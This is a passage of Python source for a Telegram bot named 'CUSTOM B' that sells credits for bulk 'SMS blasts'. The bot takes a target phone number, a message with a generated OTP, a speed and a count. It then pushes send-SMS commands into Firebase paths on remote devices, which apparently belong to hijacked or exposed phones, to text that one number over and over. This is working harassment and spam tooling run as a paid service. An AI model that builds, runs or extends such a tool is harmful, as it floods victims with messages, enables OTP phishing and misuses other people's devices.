            [InlineKeyboardButton("💳 Payments", callback_data="admin_payments")],
            [InlineKeyboardButton("🎁 Create Redeem", callback_data="admin_redeem")],
            [InlineKeyboardButton("➕ Add Admin", callback_data="admin_add")],
            [InlineKeyboardButton("🚫 Ban", callback_data="admin_ban")],
            [InlineKeyboardButton("🔓 Unban", callback_data="admin_unban")],
            [InlineKeyboardButton("📤 Broadcast", callback_data="admin_broadcast")],
            [InlineKeyboardButton("💰 Add Credits", callback_data="admin_add_credits")],
            [InlineKeyboardButton("❌ Close", callback_data="admin_close")]
        ])
        
        await update.message.reply_text(
            f"👑 **ADMIN PANEL**\n"
            f"─" * 20 + "\n"
            f"👥 Users: `{users}`\n"
            f"📤 SMS: `{total_sms}`\n"
            f"📱 Devices: `{devices}`\n"
            f"💰 Pending: `{pending}`\n"
            f"─" * 20 + "\n"
            f"❌ Type `/cancel` to close.",
            parse_mode="HTML",
            reply_markup=markup
        )
        return

    if text == "🚀 SEND SMS":
        credits = get_user_credits(user_id)
        if credits <= 0:
            await update.message.reply_text("❌ Insufficient credits!\n💳 Use `💳 BUY CREDITS`")
            return
        context.user_data['step'] = 'number'
        await update.message.reply_text(
            f"📱 **STEP 1/4 — NUMBER**\n\n"
            f"Jis number pe SMS bhejna hai woh enter karo:\n"
            f"*Example:* +919876543210\n\n"
            f"❌ Type `/cancel` to cancel.",
            parse_mode="HTML"
        )
        return

    if text == "💰 CREDITS":
        credits, total_sent, _, _ = get_user_stats(user_id)
        await update.message.reply_text(
            f"💰 **Your Credits**\n"
            f"─" * 20 + "\n"
            f"💳 Balance: `{credits}`\n"
            f"📤 Sent: `{total_sent}`\n"
            f"💡 1 credit = 1 SMS",
            parse_mode="HTML"
        )
        return

    if text == "📊 STATS":
        credits, total_sent, joined, is_admin = get_user_stats(user_id)
        devices = len(get_all_devices_fast())
        users = get_all_users_count_fast()
        total_sms = get_total_sms_fast()
        
        try:
            joined_date = datetime.strptime(joined, "%Y-%m-%d %H:%M:%S").strftime("%d/%m/%Y %H:%M")
        except:
            joined_date = joined[:16] if joined else "N/A"

        await update.message.reply_text(
            f"📊 **Your Stats**\n"
            f"─" * 20 + "\n"
            f"💰 Credits: `{credits}`\n"
            f"📤 Sent: `{total_sent}`\n"
            f"📅 Joined: `{joined_date}`\n\n"
            f"📈 **Bot Total:** `{total_sms}`",
            parse_mode="HTML"
        )
        return

    if text == "🔗 REFER":
        code = get_referral_code_fast(user_id)
        bot_username = (await context.application.bot.get_me()).username
        link = f"https://t.me/{bot_username}?start=ref_{user_id}"
        referrals, rewards = get_referral_stats_fast(user_id)
        
        await update.message.reply_text(
            f"👥 **Referral Program**\n"
            f"─" * 20 + "\n"
            f"Refer friends and get **{REFERRAL_REWARD} credits** each!\n\n"
            f"🎁 **Your Code:** `{code}`\n"
            f"🔗 **Link:** `{link}`\n\n"
            f"👥 Referrals: `{referrals}`\n"
            f"🎁 Rewards: `{rewards}` credits",
            parse_mode="HTML"
        )
        return

    if text == "🎁 REDEEM":
        await update.message.reply_text(
            f"🎁 **Redeem Code**\n"
            f"─" * 20 + "\n"
            f"Enter your redeem code:\n\n"
            f"❌ Type `/cancel` to cancel.",
            parse_mode="HTML"
        )
        context.user_data['step'] = 'redeem'
        return

    if text == "📜 HISTORY":
        logs = get_sms_logs_fast(user_id, 10)
        if not logs:
            await update.message.reply_text("📭 No history found.")
            return
        reply = "📜 **SMS HISTORY**\n" + "─" * 20 + "\n"
        for number, message, count, status, device_id, sent_at in logs:
            emoji = "✅" if status == "success" else "❌" if status == "failed" else "⏳"
            dt = sent_at[:16] if sent_at else "N/A"
            reply += f"{emoji} {number} → {count} SMS ({dt})\n"
        await update.message.reply_text(reply[:4000])
        return

    if text == "💳 BUY CREDITS":
        markup = InlineKeyboardMarkup([
            [InlineKeyboardButton("📋 1000 Credits - ₹100", callback_data="recharge_1000_100")],
            [InlineKeyboardButton("📋 7000 Credits - ₹500", callback_data="recharge_7000_500")],
            [InlineKeyboardButton("📋 10000 Credits - ₹1000", callback_data="recharge_10000_1000")],
            [InlineKeyboardButton("❌ Cancel", callback_data="recharge_cancel")]
        ])
        await update.message.reply_text(
            f"💳 **Buy Credits**\n"
            f"─" * 20 + "\n\n"
            f"📋 BASIC: 1000 Credits - ₹100\n"
            f"📋 SILVER: 7000 Credits - ₹500\n"
            f"📋 BIGGEST: 10000 Credits - ₹1000\n\n"
            f"📱 UPI: `{UPI_ID}`\n"
            f"📛 Name: {UPI_NAME}",
            parse_mode="HTML",
            reply_markup=markup
        )
        return

    if text == "🔄 TRANSFER":
        credits = get_user_credits(user_id)
        await update.message.reply_text(
            f"💸 **Transfer Credits**\n"
            f"─" * 20 + "\n"
            f"💰 Your Credits: `{credits}`\n"
            f"⚠️ You can transfer half your credits\n\n"
            f"📝 **STEP 1/2:** Enter User ID:\n\n"
            f"❌ Type `/cancel` to cancel.",
            parse_mode="HTML"
        )
        context.user_data['step'] = 'transfer_user'
        return

    if text == "📈 TRANSACTIONS":
        transactions = get_credit_transactions_fast(user_id, 10)
        if not transactions:
            await update.message.reply_text("📭 No transactions found.")
            return
        reply = "📈 **TRANSACTIONS**\n" + "─" * 20 + "\n"
        for amount, ttype, description, created_at in transactions:
            emoji = "➕" if ttype == "earned" else "➖"
            dt = created_at[:16] if created_at else "N/A"
            reply += f"{emoji} {ttype.upper()}: `{amount}` credits ({dt})\n"
        await update.message.reply_text(reply[:4000])
        return

    if text == "🎯 DAILY BONUS":
        success, result = claim_daily_bonus_fast(user_id)
        credits = get_user_credits(user_id)
        if success:
            await update.message.reply_text(
                f"🎯 **Daily Bonus Claimed!**\n"
                f"✅ +{result} credits\n"
                f"💰 Balance: `{credits}`",
                parse_mode="HTML"
            )
        else:
            await update.message.reply_text(
                f"⏳ **Already Claimed!**\n"
                f"Come back after 24 hours!\n"
                f"💰 Balance: `{credits}`",
                parse_mode="HTML"
            )
        return

    if text == "ℹ️ INFO":
        await update.message.reply_text(
            f"ℹ️ **CUSTOM B {BOT_VERSION}**\n"
            f"─" * 20 + "\n"
            f"🤖 Bulk SMS via Firebase devices\n\n"
            f"👤 Developer: {BOT_OWNER}\n"
            f"📢 Channel: {BOT_CHANNEL}\n\n"
            f"📌 Features:\n"
            f"✅ Bulk SMS\n"
            f"✅ Credits System\n"
            f"✅ Referral Program\n"
            f"✅ Daily Bonus\n"
            f"✅ Redeem Codes\n"
            f"✅ Transfer Credits\n"
            f"✅ Admin Panel\n\n"
            f"📡 APIs: {len(FIREBASE_URLS)}\n"
            f"📱 Devices: {len(get_all_devices_fast())}",
            parse_mode="HTML"
        )
        return

    await update.message.reply_text("❌ Use the buttons below.")

# ============================
# CALLBACK HANDLERS
# ============================
async def handle_callbacks(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    data = query.data

    # ✅ CANCEL SMS - Home Page Return
    if data == "cancel_sms":
        context.user_data.pop('step', None)
        context.user_data.pop('number', None)
        context.user_data.pop('message', None)
        context.user_data.pop('speed', None)
        context.user_data.pop('stop_sending', None)
        context.user_data.pop('transfer_target', None)
        
        credits, total_sent, joined, is_admin = get_user_stats(user_id)
        devices = len(get_all_devices_fast())
        users = get_all_users_count_fast()
        total_sms = get_total_sms_fast()
        
        welcome = f"""🔥 **CUSTOM B** 🔥
{users} monthly users

╔══════════════════════════════════════╗
║  👤 ROLE : {'ADMIN' if is_admin else 'FREE USER'}                ║
║  💰 CREDITS : `{credits}`              ║
║  📤 USES : `{total_sent}`              ║
║  📡 APIS : `{len(FIREBASE_URLS)}` FIREBASE(S) ║
║  📱 SCANNER : `{devices}` DEVICES     ║
╚══════════════════════════════════════╝

🚀 **TAP SEND SMS TO START** 🚀"""
        
        keyboard = get_admin_keyboard() if is_admin else get_main_keyboard()
        await query.edit_message_text(
            "❌ **Cancelled!**\n\n" + welcome,
            parse_mode="HTML",
            reply_markup=keyboard
        )
        return

    # Admin Callbacks
    if data.startswith("admin_") or data.startswith("approve_"):
        if not is_admin_fast(user_id):
            await query.edit_message_text("⛔ Unauthorized!")
            return

        if data == "admin_stats":
            users = get_all_users_count_fast()
            total_sms = get_total_sms_fast()
            devices = len(get_all_devices_fast())
            pending = len(get_pending_payments_fast())
            await query.edit_message_text(
                f"📊 **BOT STATS**\n"
                f"─" * 20 + "\n"
                f"👥 Users: `{users}`\n"
                f"📤 SMS: `{total_sms}`\n"
                f"📱 Devices: `{devices}`\n"
                f"💰 Pending: `{pending}`",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="admin_back")]])
            )
            return

        if data == "admin_payments":
            payments = get_pending_payments_fast()
            if not payments:
                await query.edit_message_text("✅ No pending payments.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="admin_back")]]))
                return
            text = "💳 **PENDING PAYMENTS**\n" + "─" * 20 + "\n"
            buttons = []
            for pid, uid, amount, credits, txn, created in payments[:10]:
                text += f"🆔 #{pid} | User: `{uid}` | ₹{amount} | {credits} credits\n"
                buttons.append([InlineKeyboardButton(f"✅ Approve #{pid}", callback_data=f"approve_{pid}")])
            buttons.append([InlineKeyboardButton("🔙 Back", callback_data="admin_back")])
            await query.edit_message_text(text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(buttons))
            return

        if data.startswith("approve_"):
            pid = int(data.split("_")[1])
            success, uid, credits = approve_payment_fast(pid, user_id)
            if success:
                await query.edit_message_text(f"✅ Payment #{pid} approved!\n👤 User: `{uid}`\n🎁 +{credits} credits", parse_mode="HTML")
                try:
                    await context.application.bot.send_message(uid, f"💰 Payment Approved!\n+{credits} credits added!")
                except:
                    pass
            else:
                await query.edit_message_text("❌ Failed to approve.")
            return

        if data == "admin_redeem":
            context.user_data['admin_step'] = 'redeem_code'
            await query.edit_message_text(
                "🎁 **Create Redeem Code**\n"
                "Enter credit amount:\n\n"
                "❌ Click Cancel to close.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin_back")]])
            )
            return

        if data == "admin_add":
            context.user_data['admin_step'] = 'add_admin'
            await query.edit_message_text(
                "➕ **Add Admin**\n"
                "Enter User ID:\n\n"
                "❌ Click Cancel to close.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin_back")]])
            )
            return

        if data == "admin_ban":
            context.user_data['admin_step'] = 'ban_user'
            await query.edit_message_text(
                "🚫 **Ban User**\n"
                "Enter User ID (optional reason):\n\n"
                "❌ Click Cancel to close.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin_back")]])
            )
            return

        if data == "admin_unban":
            context.user_data['admin_step'] = 'unban_user'
            await query.edit_message_text(
                "🔓 **Unban User**\n"
                "Enter User ID:\n\n"
                "❌ Click Cancel to close.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin_back")]])
            )
            return

        if data == "admin_broadcast":
            context.user_data['admin_step'] = 'broadcast'
            await query.edit_message_text(
                "📤 **Broadcast**\n"
                "Enter your message:\n\n"
                "❌ Click Cancel to close.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin_back")]])
            )
            return

        if data == "admin_add_credits":
            context.user_data['admin_step'] = 'add_credits_user'
            await query.edit_message_text(
                "💰 **Add Credits**\n"
                "Format: `<user_id> <amount>`\n"
                "Example: `123456789 100`\n\n"
                "❌ Click Cancel to close.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin_back")]])
            )
            return

        if data == "admin_back":
            context.user_data.pop('admin_step', None)
            await query.edit_message_text(
                "👑 **ADMIN PANEL**\n" + "─" * 20,
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("📊 Stats", callback_data="admin_stats")],
                    [InlineKeyboardButton("💳 Payments", callback_data="admin_payments")],
                    [InlineKeyboardButton("🎁 Create Redeem", callback_data="admin_redeem")],
                    [InlineKeyboardButton("➕ Add Admin", callback_data="admin_add")],
                    [InlineKeyboardButton("🚫 Ban", callback_data="admin_ban")],
                    [InlineKeyboardButton("🔓 Unban", callback_data="admin_unban")],
                    [InlineKeyboardButton("📤 Broadcast", callback_data="admin_broadcast")],
                    [InlineKeyboardButton("💰 Add Credits", callback_data="admin_add_credits")],
                    [InlineKeyboardButton("❌ Close", callback_data="admin_close")]
                ])
            )
            return

        if data == "admin_close":
            context.user_data.pop('admin_step', None)
            await query.edit_message_text("👑 Admin panel closed.", reply_markup=None)
            return

    # Speed Selection
    if data.startswith("speed_"):
        speed = data.split("_")[1]
        context.user_data['speed'] = speed
        context.user_data['step'] = 'count'

        credits = get_user_credits(user_id)
        devices = len(get_all_devices_fast())
        max_capacity = devices * 3
        apis = len(FIREBASE_URLS)

        count_buttons = []
        for i in [1, 5, 10, 25, 50, 100]:
            if i <= credits:
                count_buttons.append([InlineKeyboardButton(f"{i}", callback_data=f"count_{i}")])
        count_buttons.append([InlineKeyboardButton("✏️ Custom", callback_data="count_custom")])
        count_buttons.append([InlineKeyboardButton("❌ CANCEL", callback_data="cancel_sms")])

        await query.edit_message_text(
            f"✈️ **{speed.upper()} selected!**\n\n"
            f"📱 **STEP 4/4 — COUNT**\n"
            f"─" * 20 + "\n"
            f"🟢 Online APIs : `{apis}`\n"
            f"📱 Device Capacity: `{max_capacity}` SMS\n"
            f"💰 Your Credits: `{credits}` (max {credits} bhej sakte hain)\n\n"
            f"Kitne SMS bhejna hai?",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(count_buttons)
        )
        return

    # Count Selection
    if data.startswith("count_"):
        if data == "count_custom":
            await query.edit_message_text(
                "✏️ Enter custom count:\n\n"
                "❌ Type `/cancel` to cancel.",
                parse_mode="HTML"
            )
            context.user_data['step'] = 'custom_count'
            return
        count = int(data.split("_")[1])
        await process_sms_custom(update, context, count)
        return

    # Recharge
    if data.startswith("recharge_"):
        if data == "recharge_cancel":
            await query.edit_message_text("❌ Recharge cancelled.")
            return
        _, credits, amount = data.split("_")
        credits = int(credits)
        amount = int(amount)
        context.user_data['recharge_credits'] = credits
        context.user_data['recharge_amount'] = amount
        await query.edit_message_text(
            f"💰 **Plan: {credits} Credits**\n"
            f"💵 Amount: ₹{amount}\n\n"
            f"📱 UPI: `{UPI_ID}`\n"
            f"📛 Name: {UPI_NAME}\n\n"
            f"📸 Send transaction ID or screenshot:\n\n"
            f"❌ Click Cancel to close.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="recharge_cancel")]])
        )
        context.user_data['recharge_step'] = 'payment'
        return

    # ✅ STOP BULK SMS
    if data == "stop_bulk":
        context.user_data['stop_sending'] = True
        await query.answer("Stopping...")
        await query.edit_message_text("⏹ **Stopping SMS...**")
        return

# ============================
# PROCESS SMS - WITH STOP OPTION
# ============================
async def process_sms_custom(update: Update, context: ContextTypes.DEFAULT_TYPE, count):
    user_id = update.effective_user.id
    query = update.callback_query

    number = context.user_data.get('number')
    msg_text = context.user_data.get('message')
    speed = context.user_data.get('speed', 'MEDIUM')

    if not number or not msg_text:
        await query.edit_message_text("❌ Missing data.")
        return

    credits = get_user_credits(user_id)
    if credits < count:
        await query.edit_message_text(f"❌ Insufficient credits!\nRequired: {count}\nAvailable: {credits}")
        return

    if not deduct_credits_fast(user_id, count):
        await query.edit_message_text("❌ Failed to deduct credits.")
        return

    start_time = time.time()
    
    # ✅ STOP Button
    stop_markup = InlineKeyboardMarkup([[InlineKeyboardButton("🚫 STOP SENDING", callback_data="stop_bulk")]])

    progress_msg = await query.edit_message_text(
        f"## **SENDING SMS...**\n"
        f"0%\n\n"
        f"- ✅ SENT: 0\n"
        f"- ❌ FAILED: 0\n"
        f"- 🚫 PROGRESS: 0 / {count}\n"
        f"- ⏱️ SPEED: ⏱️ {speed.upper()}\n\n"
        f"## **CREDITS LEFT: {credits}**\n\n"
        f"🚫 STOP BUTTON DABAYEIN AGAR BEECH MEIN ROKNA HO.",
        parse_mode="HTML",
        reply_markup=stop_markup
    )

    context.user_data['stop_sending'] = False

    delay = {'fast': 0.05, 'medium': 0.1, 'slow': 0.2}.get(speed.lower(), 0.1)
    sent = 0
    failed = 0

    devices = get_all_devices_fast()
    if not devices:
        await progress_msg.edit_text("❌ No devices available!")
        return

    devices = devices[:30]

    for i in range(count):
        # ✅ Check Stop
        if context.user_data.get('stop_sending', False) or is_banned_fast(user_id):
            break

        otp = generate_otp(6)
        final_msg = re.sub(r'\{otp(:\d+)?\}', otp, msg_text)
        sent_flag = False

        for dev_id in devices[:10]:
            if context.user_data.get('stop_sending', False):
                break
            for url in FIREBASE_URLS[:5]:
                if context.user_data.get('stop_sending', False):
                    break
                path = f"clients/{dev_id}/webhookEvent/sendSms"
                payload = {"sim": 1, "to": number, "message": final_msg, "isSended": False}
                if firebase_put_fast(url, path, payload):
                    await asyncio.sleep(0.03)
                    if check_delivery_fast(url, dev_id):
                        sent_flag = True
                        sent += 1
                        break
                    else:
                        failed += 1

        if not sent_flag:
            failed += 1

        if (i + 1) % 3 == 0 or i == count - 1:
            remaining = get_user_credits(user_id)
            progress = int(((i + 1) / count) * 100)
            try:
                await progress_msg.edit_text(
                    f"## **SENDING SMS...**\n"
                    f"{progress}%\n\n"
                    f"- ✅ SENT: {sent}\n"
                    f"- ❌ FAILED: {failed}\n"
                    f"- 🚫 PROGRESS: {i + 1} / {count}\n"
                    f"- ⏱️ SPEED: ⏱️ {speed.upper()}\n\n"
                    f"## **CREDITS LEFT: {remaining}**\n\n"
                    f"🚫 STOP BUTTON DABAYEIN AGAR BEECH MEIN ROKNA HO.",
                    parse_mode="HTML",
                    reply_markup=stop_markup if i < count - 1 else None
                )
            except:
                pass

        await asyncio.sleep(delay)

    end_time = time.time()
    duration = int(end_time - start_time)
    duration_str = f"{duration // 60}m {duration % 60}s" if duration > 60 else f"{duration}s"

    update_user_sent_fast(user_id, sent)
    remaining = get_user_credits(user_id)
    masked = number[:4] + "*******" + number[-4:]

    final_text = (
        f"✅ **SMS Blast Complete!**\n"
        f"─" * 20 + "\n"
        f"📞 To: `{masked}`\n"
        f"💬 Message: `{msg_text[:30]}...`\n"
        f"✅ Sent: `{sent}`\n"
        f"❌ Failed: `{failed}`\n"
        f"⏱ Duration: `{duration_str}`\n"
        f"💰 Credits Used: `{count}`\n"
        f"💳 Remaining: `{remaining}`"
    )

    await progress_msg.edit_text(final_text, parse_mode="HTML", reply_markup=None)

    try:
        await context.application.bot.send_message(
            OWNER_ID,
            f"📤 SMS Log\n"
            f"👤 User: `{user_id}`\n"
            f"📱 To: `{number}`\n"
            f"✅ Sent: `{sent}`\n"
            f"❌ Failed: `{failed}`\n"
            f"⏱ Duration: `{duration_str}`",
            parse_mode="HTML"
        )
    except:
        pass

    context.user_data.pop('step', None)
    context.user_data.pop('number', None)
    context.user_data.pop('message', None)
    context.user_data.pop('speed', None)
    context.user_data.pop('stop_sending', None)

# ============================
# OWNER COMMANDS
# ============================
async def add_credits_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("⛔ Unauthorized.")
        return
    args = context.args
    if len(args) < 2:
        await update.message.reply_text("Usage: /addcredits <user_id> <amount>")
        return
    try:
        target = int(args[0])
        amount = int(args[1])
        add_credits_fast(target, amount)
        await update.message.reply_text(f"✅ Added {amount} credits to user {target}.")
    except:
        await update.message.reply_text("❌ Invalid input.")

async def ban_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("⛔ Unauthorized.")
        return
    args = context.args
    if len(args) < 1:
        await update.message.reply_text("Usage: /ban <user_id> [reason]")
        return
    try:
        target = int(args[0])
        reason = " ".join(args[1:]) if len(args) > 1 else "No reason"
        ban_user_fast(target, update.effective_user.id, reason)
        await update.message.reply_text(f"✅ User {target} banned.\nReason: {reason}")
    except:
        await update.message.reply_text("❌ Invalid input.")

async def unban_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("⛔ Unauthorized.")
        return
    args = context.args
    if len(args) < 1:
        await update.message.reply_text("Usage: /unban <user_id>")
        return
    try:
        target = int(args[0])
        if unban_user_fast(target):
            await update.message.reply_text(f"✅ User {target} unbanned.")
        else:
            await update.message.reply_text("❌ User was not banned.")
    except:
        await update.message.reply_text("❌ Invalid input.")

async def shutdown(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("⛔ Unauthorized.")
        return
    await update.message.reply_text("🛑 Shutting down...")
    await context.application.stop()
    os._exit(0)

async def cancel_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Universal cancel command"""
    context.user_data.pop('step', None)
    context.user_data.pop('admin_step', None)
    context.user_data.pop('recharge_step', None)
    context.user_data.pop('stop_sending', None)
    context.user_data.pop('transfer_target', None)
    context.user_data.pop('number', None)
    context.user_data.pop('message', None)
    context.user_data.pop('speed', None)
    
    user_id = update.effective_user.id
    credits, total_sent, joined, is_admin = get_user_stats(user_id)
    devices = len(get_all_devices_fast())
    users = get_all_users_count_fast()
    total_sms = get_total_sms_fast()
    
    welcome = f"""🔥 **CUSTOM B** 🔥
{users} monthly users

╔══════════════════════════════════════╗
║  👤 ROLE : {'ADMIN' if is_admin else 'FREE USER'}                ║
║  💰 CREDITS : `{credits}`              ║
║  📤 USES : `{total_sent}`              ║
║  📡 APIS : `{len(FIREBASE_URLS)}` FIREBASE(S) ║
║  📱 SCANNER : `{devices}` DEVICES     ║
╚══════════════════════════════════════╝

🚀 **TAP SEND SMS TO START** 🚀"""
    
    keyboard = get_admin_keyboard() if is_admin else get_main_keyboard()
    await update.message.reply_text(
        "❌ **Cancelled!**\n\n" + welcome,
        parse_mode="HTML",
        reply_markup=keyboard
    )

# ============================
# MAIN
# ============================
def main():
    application = Application.builder().token(TOKEN).build()

    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("cancel", cancel_command))
    application.add_handler(CommandHandler("addcredits", add_credits_cmd))
    application.add_handler(CommandHandler("ban", ban_cmd))
    application.add_handler(CommandHandler("unban", unban_cmd))
    application.add_handler(CommandHandler("shutdown", shutdown))

    application.add_handler(CallbackQueryHandler(handle_callbacks))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    application.add_handler(MessageHandler(filters.PHOTO, handle_text))

    print(f"""
╔════════════════════════════════════════════════╗
║  🔥 CUSTOM B - PREMIUM SMS BOT 🔥       ║
║  👤 Owner: {BOT_OWNER}                         ║
║  ✅ Cancel Option: EVERYWHERE                 ║
║  ✅ Stop Option: SMS SENDING                  ║
║  ✅ Home Page Return: ON CANCEL               ║
║  ✅ Welcome: {WELCOME_BONUS} | Referral: {REFERRAL_REWARD} | Daily: {DAILY_BONUS} ║
║  ✅ Fast Response                             ║
╚════════════════════════════════════════════════╝
    """)

    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
